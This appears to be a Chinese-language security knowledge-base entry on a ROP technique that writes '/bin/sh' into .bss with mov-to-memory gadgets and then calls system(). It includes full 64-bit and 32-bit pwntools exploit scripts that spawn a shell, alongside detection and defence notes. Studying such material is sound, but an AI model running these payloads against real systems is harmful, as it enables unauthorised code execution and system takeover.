---
id: binary-pwn-rop-x64-mov-r14-r15-arbitrary-write-bss-binsh
title: 64 位 ROP 任意写 gadget：pop r14; pop r15; ret 加 mov qword ptr [r14], r15; ret 把 /bin/sh 写入 .bss 再 pop rdi 调 system，32 位用 mov [edi], ebp 每次 4 字节
type: scenario
domain: binary
path: binary/pwn/rop
technique: rop-mov-r14-r15-arbitrary-write-bss-binsh
tags:
- pwn
- rop
- x64
- x86
- arbitrary-write
- bss
- gadget
- stack-overflow
- system
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1382
  verified_at: '2026-12-18T22:44:59+08:00'
  notes: 已对照原文核对：mov qword ptr [r14],r15;ret + pop r14;pop r15;ret 写 /bin/sh 到 bss(0x601060) 再 pop rdi 调 system(0x4005e0)；32位 mov dword ptr [edi],ebp + pop edi;pop ebp 写 sh(0x0804a040)，地址与原文 exp 一致；PoC 为等价整理，未复跑。
url: /docs/binary/pwn/rop/binary-pwn-rop-x64-mov-r14-r15-arbitrary-write-bss-binsh/
draft: false
kb_aliases:
- mov [r14], r15 任意写
- ROP 写 /bin/sh 到 bss
- pop r14 pop r15 写 gadget
- 32 位 mov [edi], ebp 写
- write-what-where ROP gadget
---

## 一句话结论

当程序里有栈溢出、能调 `system` 却没有现成的 `"/bin/sh"` 或 `"/bin/cat flag.txt"` 字符串时，只要 `.text` 里存在一对 `pop r14; pop r15; ret` 与 `mov qword ptr [r14], r15; ret`，就能把（8 字节的）`/bin/sh\0` 写进固定的 `.bss` 地址，再用 `pop rdi; ret` 把该地址送入 rdi 调用 `system`；32 位对应 `pop edi; pop ebp; ret` + `mov dword ptr [edi], ebp; ret`，每次只能写 4 字节（用 `sh\0\0` 或 `$0`）。

## 原理

- **任何「寄存器→内存」的 mov gadget 都是写原语**：`mov qword ptr [r14], r15 ; ret` 把 r15 的值写到 r14 指向的地址；配上 `pop r14 ; pop r15 ; ret` 就能从栈上把「目标地址、要写的 8 字节值」弹进这两个寄存器，构成任意地址写（栈上有足够空间放一个 qword 时）。
- **写哪里**：无 PIE 时 `.bss` 是固定可写地址（如 0x601060），且程序里没有任何写入该处的指令也无所谓——ROP 自己写。
- **为什么需要写**：程序只给了 `system@plt`（或 `system` 地址），参数需要自己准备；`pop rdi; ret` 只能把「已存在的字符串地址」送给 rdi，所以先造字符串再用。
- **64→32 的差异**：32 位寄存器 4 字节，对应 gadget 是 `pop edi; pop ebp; ret`（或 `pop ebp; pop edi` 顺序）+ `mov dword ptr [edi], ebp; ret`；一个 dword 只能写 4 字节，`"/bin/sh"` 需分两次写或用 `sh\0\0` / `$0` 这种 4 字节内就能成立、且能作为 argv[0] 拉起 shell 的串（`system("sh")`、`system("$0")`）。
- **栈对齐**：32 位调用 `system` 时返回地址后紧跟它的参数（cdecl），所以链尾是 `system 地址 + 返回地址占位 + bss 地址`。

## 触发条件

- 存在栈溢出可控返回地址；无 PIE 或已知 `.bss` 地址与基址。
- 二进制/gadget 集合里有 `mov qword ptr [r14], r15; ret` + `pop r14; pop r15; ret`（或 32 位 `mov dword ptr [edi], ebp; ret` + `pop edi; pop ebp; ret` 等同类寄存器的写 gadget）。
- 能调用到 `system`/`execve` 等函数（PLT 或符号地址）；目标串长度不超过一个寄存器宽度（8 字节 x64 / 4 字节 x86）或可分批写。
- 栈溢出空间足够放下整条链（64 位本例 `fgets(buf,512)`，32 位同）。

## 利用步骤

1. 确认溢出点与偏移（x64：buf 大小 + 8；x86：buf 大小 + 4）。
2. 用 `ROPgadget --binary ./bin --only "mov|pop|ret"` 找写 gadget 与设参 gadget，记录地址；找 `pop rdi; ret`（x86 无需）与 `system`（PLT/符号）。
3. 选一个固定可写的 `.bss` 地址作缓冲。
4. x64：`payload = 填充 + p64(pop_r14_r15_ret) + p64(bss) + b'/bin/sh\x00' + p64(mov_r14_r15_ret) + p64(pop_rdi_ret) + p64(bss) + p64(system)`。
5. x86：`payload = 填充 + p32(pop_edi_ebp_ret) + p32(bss) + b'sh\x00\x00' + p32(mov_edi_ebp_ret) + p32(system) + p32(0xdeadbeef) + p32(bss)`。
6. 发送后应得到 shell（或 `system("sh")` 拉起的交互 shell）。

## PoC

64 位（原文示例）：

```python
from pwn import *
p = process('./bin')
pop_rdi_ret      = 0x400893   # pop rdi ; ret
pop_r14_r15_ret  = 0x400890   # pop r14 ; pop r15 ; ret
mov_r15_to_r14   = 0x400820   # mov qword ptr [r14], r15 ; ret
bss    = 0x601060
binsh  = b'/bin/sh\x00'       # 8 字节内；b'sh\x00' + 补零也可
system = 0x4005e0

payload  = b'a' * (0x20 + 0x08)
payload += p64(pop_r14_r15_ret) + p64(bss) + binsh
payload += p64(mov_r15_to_r14)
payload += p64(pop_rdi_ret) + p64(bss) + p64(system)
p.sendline(payload)
p.interactive()
```

32 位（原文示例）：

```python
from pwn import *
p = process('./bin32')
pop_edi_ebp_ret = 0x080486da   # pop edi ; pop ebp ; ret
mov_edi_ebp     = 0x08048670   # mov dword ptr [edi], ebp ; ret
bss    = 0x0804a040
binsh  = b'sh\x00\x00'         # 32 位一次只写 4 字节；也可写 b'$0\x00\x00'
system = 0x08048430

payload  = b'a' * (0x28 + 0x04)
payload += p32(pop_edi_ebp_ret) + p32(bss) + binsh
payload += p32(mov_edi_ebp)
payload += p32(system) + p32(0xdeadbeef) + p32(bss)
p.sendline(payload)
p.interactive()
```

说明：`binsh` 必须与寄存器同宽（64 位 8 字节、32 位 4 字节），直接作为 `pop` 的值压栈；`0xdeadbeef` 是 `system` 的返回地址占位（无需回来）。

## 变体与关联

- 变体：写 gadget 可能是其它寄存器对（`mov [r13], r12`、`mov [rax], rbx`、`mov [rdx], rax` 等），按实际找到的 gadget 替换寄存器和 pop 顺序。
- 变体：需要写多于 8 字节的字符串（如 `/bin/cat flag.txt`）时，多次「设址+设值+mov」按 8 字节切片写，或改用程序自带 read 把内容读进 `.bss`。
- 关联：`system("$0")` 绕过 sh 关键字过滤见 [[binary-pwn-rop-system-dollar0-bypass-sh-filter]]；缺 pop rdi 时用 csu 设参见 [[binary-pwn-rop-x64-csu-hidden-pop-rdi-rsi-gadgets]]；MIPS 架构下的同类写 gadget 见 [[binary-pwn-rop-mips-bss-string-write-badchars-xor]]。
- 边界：无任何「寄存器→内存」mov gadget 时需转用 ret2csu 调 read 写 bss 或栈迁移后用 read 读入字符串；PIE 需先泄漏基址。

## 检测与防御

- 防御：开启 PIE/ASLR 让 `.bss` 与 gadget 地址随机化；Full RELRO；`-fstack-protector-all` + NX。
- 检测：崩溃转储/核心中 rip 连续指向 `pop r14; pop r15; ret` → `mov [r14], r15; ret` 型地址对，且栈上相邻出现 `.bss` 区地址与小字符串常量；运行期 `.bss` 出现 `/bin/sh` 类内容变化。
- 响应：开启 CFI/ROP 防护（如 Intel CET shadow stack、`-fcf-protection`）可阻断此类 ret 链。
